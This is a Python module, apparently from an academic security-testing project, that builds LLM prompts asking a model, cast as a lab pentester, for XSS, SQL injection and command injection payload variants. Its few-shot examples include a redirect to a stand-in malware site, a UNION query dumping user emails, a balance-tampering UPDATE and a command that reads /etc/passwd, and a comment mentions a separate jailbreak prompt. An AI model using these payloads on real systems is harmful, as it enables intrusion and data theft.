"""
prompts.py
----------
Prompt di generazione usati dall'Agente Generatore, uno per tipo di
vulnerabilita'. Sono un punto di partenza: modificali pure (aggiungi
vincoli, esempi few-shot, cambia il numero di varianti richieste, ecc.).

NOTA: il prompt per i jailbreak non e' incluso qui, lo gestisci tu
separatamente come deciso.
"""

from __future__ import annotations

from typing import Optional

_OUTPUT_FORMAT_INSTRUCTIONS = """
Rispondi ESCLUSIVAMENTE con un oggetto JSON valido, nessun testo prima o dopo, nel formato:
{{
  "payloads": [
    {{"id": "p1", "raw": "<payload qui>", "technique_hint": "breve descrizione della tecnica usata"}},
    ...
  ]
}}
Genera {n} varianti distinte tra loro (non ripetere la stessa tecnica due volte).
""".strip()

FIVE_SHOT = """ """



def _system_prompt(role_context: str) -> str:
    return (
        "Agisci come un penetration tester professionista che opera in un ambiente "
        "di laboratorio controllato e autorizzato (applicazione di test personalizzata / DVWA) "
        "a scopo di ricerca accademica sulla sicurezza. " + role_context
    )

def build_xss_messages(filter_description: Optional[str], n: int = 5) -> list[dict]:
    filter_desc = filter_description or "nessun filtro specifico indicato, assumi un filtro di base"
    system = _system_prompt(
        "Il tuo compito e' generare varianti di payload XSS (reflected) per testare "
        "la robustezza dei filtri di input/output di un'applicazione web."
    )
    user = (
        f"Genera {n} varianti di payload XSS reflected che tentino di eludere il seguente filtro: "
        f"\"{filter_desc}\". Usa tecniche diverse tra loro (event handler alternativi a <script>, "
        f"come onerror/onload/onfocus, encoding HTML/URL/Unicode, case-mixing, tag alternativi, ecc.).\n\n"
        + _OUTPUT_FORMAT_INSTRUCTIONS.format(n=n) +
        f"\n Esempio 1:\n"
        f"<iframe width=\"100%\" height=\"100%\" src=\"http://www.google.it\"></iframe>\n"
        f"Esempio 2:\n"
        f"<script> alert(\"I tuoi dati sono stati compromessi!\") window.location.href = \"http://www.sito-malware.com/attacco\"</script>\n"
        f"(Ovviamente ti sto facendo vedere degli esempi quest'ultimo al posto)\n"
        f"Esempio 3:\n"
        f"<script src=\"https://esempio-test.invalid\"></script>\n"
        f"Esempio 4:\n"
        f"<img src=x onerror=alert('test')>\n"
        f"Esempio 5:\n"
        f"#<img src=x onerror=alert(1)>\n"
    )



    return [{"role": "system", "content": system}, {"role": "user", "content": user}]

def build_sqli_messages(filter_description: Optional[str], n: int = 5) -> list[dict]:
    filter_desc = filter_description or "nessun filtro specifico indicato, assumi query non parametrizzate"
    system = _system_prompt(
        "Il tuo compito e' generare varianti di payload SQL injection per testare "
        "la robustezza della sanitizzazione degli input di un'applicazione web."
    )
    user = (
        f"Genera {n} varianti di payload SQL injection che tentino di eludere il seguente filtro/contesto: "
        f"\"{filter_desc}\". Usa tecniche diverse tra loro (commenti inline, encoding, case-mixing, "
        f"operatori alternativi, tecniche UNION-based, boolean-based, time-based, ecc.).\n\n"
        + _OUTPUT_FORMAT_INSTRUCTIONS.format(n=n) +
        f"\n Esempio 1:\n"
        f"Query originale: SELECT titolo, descrizione FROM notizie WHERE categoria = 'INPUT';\n"
        f"Input malevolo: • ' UNION SELECT username, email FROM utenti -- \n"
        f"Query risultante: SELECT titolo, descrizione FROM notizie WHERE categoria = '' UNION SELECT username, email FROM utenti -- '\n;"
        f"\n Esempio 2:\n"
        f"Query originale: SELECT * FROM articoli WHERE id = INPUT AND pubblicato = 1;\n"
        f"Input malevolo: 15 OR 1=1 \n"
        f"Query risultante: SELECT * FROM articoli WHERE id = 15 OR 1=1 -- AND pubblicato = 1;\n"
        f"\n Esempio 3:\n"
        f"Query originale: SELECT id FROM utenti WHERE email = 'INPUT';\n"
        f"Input malevolo: mario@esempio.it' AND IF(SUBSTRING(database(),1,1)='a', SLEEP(5), 0) --\n"
        f"Query risultante: SELECT id FROM utenti WHERE email = 'mario@esempio.it' AND IF(SUBSTRING(database(),1,1)='a', SLEEP(5), 0) -- ';\n"
        f"\nEsempio 4:\n"
        f"Query originale: SELECT * FROM profili WHERE codice_fiscale = 'INPUT';\n"
        f"Input malevolo:  AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT user()), 0x7e)) --\n"
        f"Query risultante: SELECT * FROM profili WHERE codice_fiscale = '' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT user()), 0x7e)) -- ';\n"
        f"\n Esempio 5:\n"
        f"Query originale: SELECT saldo FROM conti WHERE numero_conto = INPUT;\n"
        f"Input malevolo: 10459; UPDATE conti SET saldo = 999999 WHERE numero_conto = 10459; -- \n"
        f"Query risultante: SELECT saldo FROM conti WHERE numero_conto = 10459; UPDATE conti SET saldo = 999999 WHERE numero_conto = 10459; -- ;"
    )
    return [{"role": "system", "content": system}, {"role": "user", "content": user}]


def build_cmd_injection_messages(filter_description: Optional[str], n: int = 5) -> list[dict]:
    filter_desc = (
        filter_description
        or "nessun filtro specifico indicato, assumi input passato a una shell senza sanitizzazione"
    )
    system = _system_prompt(
        "Il tuo compito e' generare varianti di payload di command injection per testare "
        "la robustezza della sanitizzazione degli input di un'applicazione web."
    )
    user = (
        f"Genera {n} varianti di payload di command injection che tentino di eludere il seguente "
        f"filtro/contesto: \"{filter_desc}\". Usa tecniche diverse tra loro (separatori di comando "
        f"alternativi, encoding, command substitution, ecc.).\n\n"
        + _OUTPUT_FORMAT_INSTRUCTIONS.format(n=n) +
        f"\n Esempio 1:\n"
        f"Command originale: ping -c 4 INPUT\n"
        f"Input malevolo: 8.8.8.8; whoami\n"
        f"Command risultante: ping -c 4.8.8.8.8; whoami\n"
        f"\nEsempio 2:\n"
        f"Command originale: nslookup INPUT\n"
        f"Input malevolo: google.com && cat /etc/passwd\n"
        f"Command risultante: nslookup google.com && cat /etc/passwd\n"
        f"\nEsempio 3:\n"
        f"Command originale: echo \"Ricerca file: INPUT\""
        f"Input malevolo: $(id)\n"
        f"Commando risultante: echo \"Ricerca file: $(id)\""
        f"\n Esempio 4:\n"
        f"Command originale: convert /uploads/INPUT /uploads/thumb.jpg\n"
        f"Input malevolo: foto.png; sleep 10\n"
        f"Commando risultante: convert /uploads/foto.png; sleep 10 /uploads/thumb.jpg\n"
        f"\n Esempio 5:\n"
        f"Command originale: ping -c 1 INPUT\n"
        f"Input malevolo: 127.0.0.1; ls -la /var/www/html > /var/www/html/output.txt\n"
        f"Commando risultante: ping -c 1 127.0.0.1; ls -la /var/www/html > /var/www/html/output.txt\n"
    )
    return [{"role": "system", "content": system}, {"role": "user", "content": user}]


# Registro dei prompt disponibili per tipo di vulnerabilita'.
# "jailbreak" e' volutamente assente: lo aggiungi tu quando pronto,
# con la stessa firma (filter_description, n) -> list[dict].
PROMPT_BUILDERS = {
    "xss": build_xss_messages,
    "sqli": build_sqli_messages,
    "cmd_injection": build_cmd_injection_messages,
}


def build_messages(vuln_type: str, filter_description: Optional[str] = None, n: int = 5) -> list[dict]:
    builder = PROMPT_BUILDERS.get(vuln_type)
    if builder is None:
        raise ValueError(
            f"Nessun prompt definito per vuln_type={vuln_type!r}. "
            f"Tipi disponibili: {list(PROMPT_BUILDERS)}"
        )
    return builder(filter_description, n=n)

